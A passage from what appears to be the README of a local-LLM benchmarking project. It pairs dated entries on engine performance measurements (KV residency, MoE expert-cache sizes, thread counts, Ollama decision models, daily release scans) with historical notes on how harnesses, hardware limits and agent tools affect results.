floor gives the operative answer: **5,120 MiB -> 911 MiB free, 5,376 -> 683 MiB free (~83 tok/s, +75 % over
cache-off), 5,632 -> 453 MiB free (fails)**. So the largest admissible rung is **5,376**, the ceiling is set by
the floor and not by the flag, and any clamped run must be labelled as clamped. Prediction scored **1/3** -
the refusal I expected never happens, which is the part worth keeping. Idle-VRAM baseline differs between
sessions (831 MiB clean vs ~1,982 earlier), so compare engine-only figures across days.

**2026-10-20 &middot; [KV residency is a 9-11x decode lever, and 2026-10-16 measured it as nothing](../ai_bench/queue-20261016-shortlist/q1-kv-residency-20261020.md)**
&ndash; a replication that contradicted its own predecessor and then explained it. `--kv-resident 32768` at a
fixed 2 GiB budget: **7.6 &rarr; 69.1 tok/s** median decode (94 requests per arm, no overlap), repeat at
**83.0**, letters **92/93 in all four arm-runs**. The control reproduced across dates (7.2 then 7.6) while the
treatment moved **8.5x** - because the 10-16 arm ran **42 seconds after a 12,838-second Colibri run**, so the
lesson is that a rate inherits the machine's prior workload. Also records my own error: I declared the item
"never started" from a stale `status.json` while `REPORT.md` and `AGENTS.md` both had it as run.

**2026-10-20 &middot; [16 threads against 8: real at rung 0, absent where it matters](../ai_bench/queue-20261016-shortlist/q2b-thread-rerun-20261020.md)**
&ndash; the follow-up that prices the one inherited setting inside today's own result. Same build (**b11480**),
same flags, **only `-t` different**, order forward then backward, n=2 per arm: **+3.5 %** at rung 0
(**t=8 48.80 &rarr; t=16 50.50** tok/s) but **+0.5 %** at rung 4096 (**76.51 &rarr; 76.86**) - the expert cache
takes the work off the CPU, so the extra threads have nothing left to parallelise. Prediction scored **4/4**.
The caveat that keeps it out of the recommendations: at rung 0 the 3.5 % is **inside the arm's own 5.6-7.9 %
spread**, so resolving a cache-off thread effect needs n&ge;4 or a longer decode than 160 tokens. Also caught
an artifact worth not repeating: **the first request after a load reports ~99 tok/s prefill and the second
50-60**, because the second prompt hits the prompt cache - a warmed prefill row measures cache reuse.

**2026-10-20 &middot; [The `--moe-cache-mib` ladder: monotone to the top rung, and the prediction was wrong](../ai_bench/queue-20261016-shortlist/q2-moe-cache-ladder-20261020.md)**
&ndash; the 10-16 queue's q2, declared "never started", run through its own runner (1,882 s) on staged
**b11480** (LRU), `-t 8`, `--cpu-moe --load-mode none`, cold machine. Every clause of the recorded
prediction fails: the curve is **monotone after a dead zone**, the control is **47-50 tok/s** not 35-40,
and the **top rung wins**. Decode: **47.4 / 45.3 / 45.7 / 58.6 / 66.8 / 78.3** tok/s at **0 / 256 / 512 /
1024 / 2048 / 4096** MiB - **+65 % at 4,096**, with the letters **90/93 at every rung**, so the knob moves
the rate and not the answers. Prefill gains first (72 &rarr; 101 by 512 MiB) then flattens; decode gains
last. Two controls were needed before the number was usable: **rung order vs the Windows file cache**
(warm-file-cache rerun: rung 0 50.25 against 47.44, rung 4096 79.39 against 78.28 - a **6 %** artifact, not
65 %), and **engagement**, because b11480 logs ***no*** MoE-cache line and a silent knob is indistinguishable
from an inert one by speed: **VRAM settles it at +264 / +1,034 / +4,106 MiB** for the 256 / 1024 / 4096
rungs, within 10 MiB of what was asked. At 4,096 the card sits at **11,335 of 12,227 MiB**, so 6,144 is a
*floor* question, not a rate question. b11480 is **LRU**; post-b11732 is SLRU, so these values do not
transfer.

**2026-10-20 &middot; [Ollama 0.40.6's native decision path: same verdicts, same numbers to within 1.7 pp, and a much looser answer](../ai_bench/ollama-decision-20261020/REPORT.md)**
&ndash; the item owed since 2026-10-16 is closed, and it closes as a **reproduction with a caveat that
matters if anyone wires it in**. The installed build turned out to be **0.40.6, not 0.40.4** (auto-updated),
so the replay cost no download; `ollama create` accepted the decision architecture on the first attempt, and
`ollama ps` shows the model on **1.1 GB, 100 % GPU, runner `llamacpp`**. On the frozen 18 windows, at the
frozen 0.85 threshold, the native `--ask` path scores **14/18, 0/4 stalls caught, 0/14 false alarms** -
cell for cell the recorded llama.cpp row - and its probabilities track the reference to **0.0168 max / 0.0052
mean absolute delta**, i.e. the same vector moved by half a point, not a different answer. Latency **94 ms
median, 125 ms warm p95** against the reference's 94/183, so the "nearer Colibri's 1.7-2.1 s" guess was wrong
in the other direction. **The finding:** asked for a yes/no verdict the CLI answers **"yes" on 14 of 18
windows** - catching **4/4 stalls with 10/14 false alarms**, where the lab's own rule R6 gets 4/4 with 1/14.
The confidence, not the verdict, is the usable output. Deterministic on a second full pass (18/18 identical).
Model unloaded; gates 39.06 GiB free physical. No download, no engine bump, no gate change.

**2026-10-20 &middot; [Daily news scan: Strata shipped 0.2.1 and closed 1,300 issues, and the reference model's engine is the one that loses decode with context](NEWS-2026-10-20.md)**
&ndash; a stable release one day after the beta, and a tracker reset that makes "closed" unreadable as
evidence. **Strata v0.2.1** (2026-10-20T08:19:38Z, `prerelease: false`) carries engine **0.1.46**;
seven of its eight new defaults are Radeon/Linux/Intel/two-card, and what reaches this box is the
**draft layer counted in the fit check (~1 GB with MTP on)** against a 0.5 GiB free-VRAM floor. On
**2026-10-19T15:50-15:57Z** the maintainer closed **>1,300** issues/PRs including **#2940, #2856,
#2894, #3059, #2936, #3140, #3166** &ndash; so I re-read the source at `v0.2.1` and found the
**`presence_penalty: 1.5` still merged under every non-thinking request** (`serve/server.py:4675`),
i.e. #2940's mechanism survives its own issue. **#3189** supplies the first engine-version table in
our architecture class: **+9.5 % at 16K and +10.7 % at 32K for 0.1.45 &rarr; 0.1.45.3 on an RTX
5090, and nothing from 0.1.45.3 &rarr; 0.1.46** &ndash; alongside a start-to-start noise floor of
**8-28 %** (**#1332**), twelve times our own. **#2464** measures the reference model on Strata's own
q36 engine: **109 / 85.7 / 40.3 / 23.4 / 14.6 tok/s** at **256 / 4K / 32K / 65K / 114K** tokens
where **llama.cpp holds ~90**, with **fp32 KV at 45,056 B/token** in the setup source. Also: our
**Coder pack was re-indexed upstream on 2026-10-19** while `setup.py` still pins the old revision;
llama.cpp's **#30865** changed the **Kolibri-1 router's precision** (name the build); Colibri gave
**qwen36 a CUDA chain for GGUF plus its MTP head**, turning the backend trap into a two-arm probe;
and a 10-19 paper (**2610.26632**) puts a **92.5 pp** number on state that cannot be re-observed.
Seven ranked items, the "nothing moved" list, and no download, engine, inference or benchmark.
Reading only.

**2026-10-19 &middot; [Daily news scan: Strata shipped an app, and the decode regression got a named commit and a one-variable switch](NEWS-2026-10-19.md)**
&ndash; yesterday's headline number does not survive its own thread. **#2936** bisected 315 commits to
**`661ff29`**, which flipped `STRATA_ADAPT_OVERLAP` from ON to **opt-in on every backend** at 0.1.44;
**`=1` restores 0.1.43**. The same reporter then added an ESXi **NUMA-pinning** arm that moved one arm by
**+22.6 %**, so the pinned table reads **&minus;7.5 to &minus;13.6 %**, not &minus;23/&minus;27 &ndash;
and retracted their own earlier attribution. The flip was made because **Blackwell desktops lose
19-21 % with overlap on**, i.e. **our card's class**, so for us the default is probably the faster arm.
**Strata v0.2.0-beta** (2026-10-19T13:52Z) is `releases/latest` on a tag that says `-beta`, carrying
engine **0.1.45.3** &ndash; and its notes never mention `sm_120`, though the engine has since acquired a
per-architecture kernel table for it (**five bitwise switches**, measured with every expert in VRAM).
Setup also stopped writing half the logical threads: **12 &rarr; 24 workers on this box**, a confound
between versions. **llama.cpp replaced the MoE cache's policy with 50/50 SLRU** (**#30637**, merged
2026-10-19T11:28Z, 1-5 % over LRU) &ndash; our staged b11480 is still LRU, so a `--moe-cache-mib` ladder
now measures one build's policy; **#30449** and **#30793** add a first-request TTFT term
(**10 s &rarr; 60 s+**) that our 64-token warmup would hide; **#2894** falsifies the `--build` workaround
for the reference model; **#2856** reports the 0.1.45 prefill chunk returning **unrelated output** on
Windows above ~512 tokens with `--prefill 512` as the fix; and a 10-16 paper (**2610.23818**) finally
names the shape our own MTP result has &ndash; **1.34&times; acceptance for 1.54&times; longer
completions**. Seven ranked items, the "nothing moved" list, and no download, engine, inference or
benchmark. Reading only.

**2026-10-18 &middot; [Daily news scan: Strata 0.1.45's regression is now measured by two more people, and Kolibri-1 got a standard quantizer](NEWS-2026-10-18.md)**
&ndash; the release's own users have now priced it. **#2936** bisects the decode regression on a single
RTX 3090 with identical builds, submodule and pins: **&minus;6 %/&minus;8 % at 0.1.44.1** and
**&minus;23 %/&minus;27 % at 0.1.45**, with build pins and the CPU expert pool ruled out by measurement
(82-85 &micro;s/expert on both) and the tell-tale shape of a GPU waiting rather than computing slower
(**182 &rarr; 166 W** while host CPU busy rises 50.2 &rarr; 56.9 %); **#3056** is the counterweight
(prefill **+46 %** on sm_75, bitwise verified). **#2940** is worse in kind, not degree: 0.1.45's server
puts the model card's **`presence_penalty: 1.5`** onto non-thinking requests **including
`temperature: 0`**, for ~25 % of decode, and a reporter's follow-up was **retracted** because a second
44 GB engine was being reloaded into RAM mid-bench &ndash; our own one-workload rule, priced by someone
else. **#2932** gives the byte-identity claim its first measured counterexample on a card it excludes
(**12 of 12 greedy texts differ**, gfx906). Also: the Colibri GGUF question was answered by another
user and turns out **quantisation-specific** (IQ4_NL/Q6_K interleaved at 80-87 GB/s, IQ2_S per-row at
~16 GB/s &mdash; our Q4_K is not named), **#3059** offers **+26.3 % decode with identical text** from a
Windows file-cache patch at our exact RAM/card class, `bartowski` published a **standard-quantizer
Kolibri Q3_K_M** 96.6 MB from ours, gpt-oss-120b's block is now **measured at 61.49 GiB against 58.46
usable**, and llama.cpp's rolling builds turn out to be flagged `prerelease` by construction, so that
field means nothing there. Seven ranked items, the "nothing moved" list, and no download, engine,
inference or benchmark. Reading only.

**2026-10-17 &middot; [Daily news scan: Kolibri-1 left the fork, and Strata 0.1.45 landed with regressions](NEWS-2026-10-17.md)**
&ndash; three state changes, each forcing a decision. **llama.cpp merged Kolibri-1 upstream** (PR #30673,
2026-10-17T11:00Z) &mdash; our Kolibri rows came from the community `hob-b11434` patch, and whether the
staged Q3_K_M file loads in the upstream loader is the untested question. **Strata v0.1.45** shipped the
same morning and had three regression reports within eight hours, including a Windows setup that refuses
the prebuilt engine for Qwen3.6-35B-A3B even though it advertises sm_120, so the reference model on the
second engine is blocked on a source build; the release also prices `--parallel` against a 12 GB card
(a lone request 4-11% slower, no slots at 32K), changes long-prompt text with its bigger prompt chunk,
and its byte-identity tests never touched sm_120 or the RTX 5070. An older report (**#2453**) has a
repeatable **69.2 &rarr; 55-58.8 tok/s** Windows/NVIDIA regression between 0.1.42 and 0.1.44.1, which
bounds our own "the engine bump is speed-neutral" note. Also: Colibri can now **read GGUF natively with
16-row CPU interleaving** (#2130), Strata **#1928** explains with line references why greedy output can
depend on wall-clock timing, and **#2901** gives the first external count of our own loop class (11% of
>3K-token sessions, 5.7% of tokens). Seven-ranked shortlist, the "nothing moved" list, and no download,
engine, inference or benchmark. Reading only.

**2026-10-16 &middot; [Daily news scan: the expert cache was already upstream](NEWS-2026-10-16.md)**
&ndash; the first entry of a **daily** scan, and it corrects the one before it: llama.cpp's MoE expert
cache is not blocked on an unmerged PR at all &mdash; **`--moe-cache-mib` merged 2026-10-07** (PR
#29887, first shipped in **b11480**), one day after our pinned b11461 and one day before the 10-11
note concluded there was no upstream flag to set, and the community numbers on 12 GB cards say the
cache size is **non-monotonic** (32 &rarr; 12 tok/s at 8 GB, 35 &rarr; 45 at 2.4 GB), so a test is a
ladder. Also: the KV-residency-versus-expert-cache trade now has other people's measurements on
10-12 GB cards; Ollama 0.40.4 made decision models a first-class type (and `clef:cloud` exists);
the core HF packs did not move and gpt-oss-120b is still 59 GiB against 58.46 usable. Seven ranked
items, the "nothing moved" list, and no download, engine, inference or benchmark. Reading only.

**2026-10-15 &middot; [The paused queue's remainder, and what a second engine costs](../ai_bench/overnight-20261011/REPORT.md)**
&ndash; the two owed repeats came back exactly as predicted (**Qwen3.6 90/93, Strata 92/93**, the same counts
as night 1, letters identical, prose moved 1.90 &rarr; 1.89), which is the first *repeat* of the reasoning
instrument across runs. The decision-model replay held its detection prediction (**0/4 stalls caught**,
14/18 at 0.85, zero flags either way &mdash; the same shape Laya gives) and refuted its latency prediction by
~10x: warm p95 **2 937 ms** then **3 703 ms** against a predicted 20-35 s, so the 3 s gate verdict flips
between samples and the earlier "27.56 s is sequence-length cost, no engine will fix it" reading is dead.
And the Colibri comparison that has been owed since 10-11 was measured rather than guessed: its Qwen3.6 pack
costs **65.7 s/item** at the engine's default cache, **45.1 s/item** at `--cap 32`, i.e. **~14-20 hours**
for the 1,100-item knowledge set &mdash; a night, not a queue item, and three defects that would have made its
result lie were fixed first (the model id, a `coli setup` call against a complete directory, and a result
file that named Laya while the engine served GLiNER).

**2026-10-10 &middot; [The tied-topic expansion: reasoning, facts, papers](KNOWLEDGE-DEEP-2026-10-10.md)**
&ndash; 93 shared-correct items answered with justification (90/93 vs 92/93, paired p = 0.625, no reasoning
difference), one reproducible failure mode in Qwen3.6 (correct derivation, wrong letter), a pinned
Wikipedia corpus used to verify a 25-fact list and three papers per stack, and the parse lesson that a
scoring convention can manufacture a 4.3-point gap.

**2026-10-10 &middot; [Two instruments, four profiles, and a rule that reverses four readings](../ai_bench/new-items-20261007/RECENT-WORK-2026-10-10.html)**
&ndash; the knowledge A/B (Qwen3.6 Q4_K_M 974/1100 = 88.5 % vs Qwen3.8-Flash-Next Q2_0 987/1100 = 89.7 %,
a 1.2-point gap against a 1.33-point standard error &mdash; indistinguishable, and the predicted low-bit
recall penalty did not appear), the Intel Arc iGPU measured at **0.39x** the RTX 5070 (with the first
attempt void because `CUDA_VISIBLE_DEVICES=''` means *unset*), the **starter-baseline rule** that
reversed four readings, and four nine-task profiles with `repo2` as the new discriminator.

**2026-10-09 &middot; [The new-task suite, measured end to end](../ai_bench/new-items-20261007/RECENT-WORK-2026-10-09.html)**
&ndash; the 414-check ranking (events/paths retired), Swift's context ladder (32,768 or nothing), the
Strata port and the two bugs it had to fix, and the variance work.

### Earlier reports (September 2026)

September 23: [completed follow-up results](FOLLOWUP-RESULTS-2026-09-23.md),
[trace review](COMPLETION-REVIEW-2026-09-23.md) and
[fixed completion experiment](COMPLETION-PLAN-2026-09-23.md).
The [report for that cycle](../ai_bench/completion-20260923-v1/REPORT.md) and its status.json are where to
look before re-running any of it. The completion and overnight v3 queues finished with cleanup verified.
[Memory-qualified CPU reruns](CPU-HEADROOM-PLAN-2026-09-23.md) are prepared and held for headroom; the
original results remain separate.

September 22 continuation: [Go comparison evidence](CONTINUATION-RESULTS-2026-09-22.md),
[staged versus one-shot smoke](STAGING-RESULTS-2026-09-22.md), and
[Bonsai packing measurements](PACKING-RESULTS-2026-09-22.md).
The staging smoke hit its wall limit in both treatments, so the 30-run main
comparison remains held. Read each report's run status and limitations before
using its measurements.

September 20: [results](RESULTS-2026-09-20.md) tracked evaluator v2, the Ollama replay of that week, a pinned Pi comparison, and Bonsai 2 compatibility. Read that report's status before treating the round as complete.

September 20 review: [research and audit](REVIEW-2026-09-20.md) covers that week's releases and corrects the historical cycle-failure explanation. Rechecking archived programs also exposed a self-test data overwrite in the Claude artifact; original scores are preserved.

## Background and history (September 2026)

Everything from here down predates the 64 GB upgrade and the nine-battery suite. It is kept because the
harness comparisons are still the best thing written here about *why* two harnesses give different answers,
and because the historical recommendation is a record of what this box could do at 32 GB. Read it as
history: the current recommendations are [section 1](#1-what-we-would-run-today).

## LLM vs harness (how they relate)

```mermaid
flowchart LR
    U([Your task]) --> H
    subgraph H["HARNESS (does the work)"]
      direction TB
      L["agent loop:<br/>plan, call tools,<br/>manage context, apply edits"]
      T["tools:<br/>read/write files,<br/>run terminal, web search"]
      L <--> T
    end
    H -->|"prompt + list of available tools"| M
    M -->|"reply: text or a tool call"| H
    subgraph M["LLM (does the thinking)"]
      B["picks the next action;<br/>emits text or a tool call.<br/>served locally by Ollama<br/>or by a cloud API"]
    end
    H --> R([Result])
```

*The LLM is the brain; the harness is the body. The model only predicts text, it cannot touch your files
or run commands. The harness wraps it in a loop: it sends the model a prompt plus the list of tools it may
use, the model replies with either an answer or a tool call, and the harness executes that call (read a
file, run a command), feeds the result back, and repeats until the task is done. The model is swappable,
served locally by Ollama or by a cloud API, without changing the harness around it.*

### Why the same model gives different results in different harnesses

Point two harnesses at the identical Ollama endpoint and the same model, and you will still get different
behavior, sometimes wildly. The model is only one input; the harness controls everything around it:

- **System prompt and instructions** it wraps the request in. Each harness injects its own, often large,
  and that steering changes what the model does.
- **Which tools it exposes, and how it parses tool calls back** (native function-calling vs treating them
  as plain text). This is not cosmetic: opencode did nothing with qwen2.5-coder:7b because that model
  emitted its tool call as inline text, yet the same harness worked with qwen3-coder:30b, which emits
  native tool calls. Same endpoint, same task, opposite outcome.
- **Context it feeds in** - which files, how much history, the repo map, and how it compacts when the
  window fills. More or better context changes the answer.
- **The loop** - whether it plans first, works one step at a time, verifies and retries, or just fires a
  single shot. On hard tasks this is the biggest differentiator of all.
- **Model options it sets** - temperature, num_ctx, and whether "thinking" is on or off.

So "which model" is a smaller lever than most people expect. "Which harness, and how it is configured"
often decides whether a task actually completes.

### Breaking a large spec into small pieces (who is best)

For taking a big specification and working it incrementally instead of over-reaching:

- **Claude Code (best):** plans before it acts (plan mode), keeps a to-do list and does one item at a
  time, and can delegate scoped pieces to subagents. Purpose-built for decomposition.
- **DeepSeek Harness (dsh):** architecturally suited (goal / workflow / subagent / context-compaction
  plugins) but a dev preview, so less proven.
- **Aider (architect mode):** the practical local choice - it separates planning from editing and is
  naturally scoped to the files you add, so changes stay small. You drive the decomposition more than it
  does.
- **Open Interpreter:** weakest here - a step executor, not a long-horizon planner; it tends to just start
  doing rather than break the work down.

The discipline is really in the loop, not just the tool: a plan-first, small-diffs, iterate-and-verify
pattern (explore, write a plan, gate it, then implement and verify one small piece at a time) imposes
decomposition on whatever model you use.

The ranking above is from each harness's design (the features for staying scoped on hard, long tasks).
We also ran a measured head-to-head on a 7-part spec ([DECOMPOSITION-TEST.md](DECOMPOSITION-TEST.md)):
**all three completed it correctly**, so a medium spec does not separate them - Claude Code was fastest,
Aider's architect mode was the most transparent about its plan-implement-review loop, and a local
qwen3-coder:30b driving Aider handled the whole spec. Finding where each over-reaches needs a much larger
spec.

## TL;DR for a 12 GB / 32 GB box

*This section predates the RAM upgrade to 64 GB and the nine-battery suite at the top of this file.
Its hardware arithmetic still holds - low active parameters decide whether CPU offload is usable - but
take the model list, the 32 GB reference and the harness pick as historical.*

- **Inference harness: Ollama.** Easiest, GPU-accelerated on Blackwell, OpenAI-compatible API, every agent
  tool plugs into it. LM Studio is a fine GUI alternative; llama.cpp for max control; vLLM only if you are
  serving many concurrent users (needs Docker + more VRAM).
- **What runs well locally:**
  - 7-14B dense at Q4/Q8 -> fully on GPU, fast (60-120 tok/s). The daily-driver class.
  - 30B **MoE with ~3B active** -> runs with CPU offload at a usable ~34-37 tok/s. Punches above its class.
  - 30B **dense** -> technically loads via offload but ~4-5 tok/s. Not practical here.
  - 100B+ / 1T models (Kimi, DeepSeek V4-Pro) -> do NOT run on this box. Cloud/API only.
- **The one rule that matters at 12 GB:** for anything above ~14B, only low-active-param MoE is usable.
  Active parameters, not total size, decide whether CPU offload wrecks your speed.
- **Agent harness:** Claude Code (cloud) for the hard work; **Aider** + **Open Interpreter** drive local
  models well; **DeepSeek Harness (dsh)** is promising but early; **opencode** works on local Ollama once
  you fix the config (127.0.0.1 + apiKey) and use a native-tool-calling model - see
  [OPENCODE-OLLAMA.md](OPENCODE-OLLAMA.md).
- **Local vs frontier:** on a well-specified medium task (a 7-part spec) local qwen3-coder:30b *matched*
  GPT-6 Astra, Claude, and DeepSeek V4-Pro - all correct. But on a harder spec (a dependency graph with
  topological `plan` and cycle detection) the local model dropped to **8/10** (it missed cycle detection
  and failed its own self-test) while every frontier option held **10/10**. That is the ceiling: locals
  are competitive up to real algorithmic complexity, past which the remote edge is real. See
  [BASELINE-REMOTE.md](BASELINE-REMOTE.md) and [HARD-SPEC-TEST.md](HARD-SPEC-TEST.md).

Earlier baseline: [September 15 experiments](RESULTS-2026-09-15.md) add Pi, OmniCoder, a small Smoffyy variant, and a CPU-only baseline. The historical recommendations below precede that round.

Follow-up: [September 16 repeated trials](RESULTS-2026-09-16-OVERNIGHT.md) and [large tool-call streaming diagnosis](STREAMING-DIAGNOSIS-2026-09-16.md). The overnight hard-task failures exposed an output-limit configuration problem; see the diagnosis before interpreting their 0/10 scores.

## License

[FSL-1.1-MIT](LICENSE) - the Functional Source License, Version 1.1: source-available, usable for anything
except a competing commercial product or service, with each version converting to MIT on its second
anniversary. It is **not** an OSI open-source licence, so do not describe it as one. [NOTICE.md](NOTICE.md)
records the third-party datasets and model outputs inside `instruments/`, whose own terms still apply.
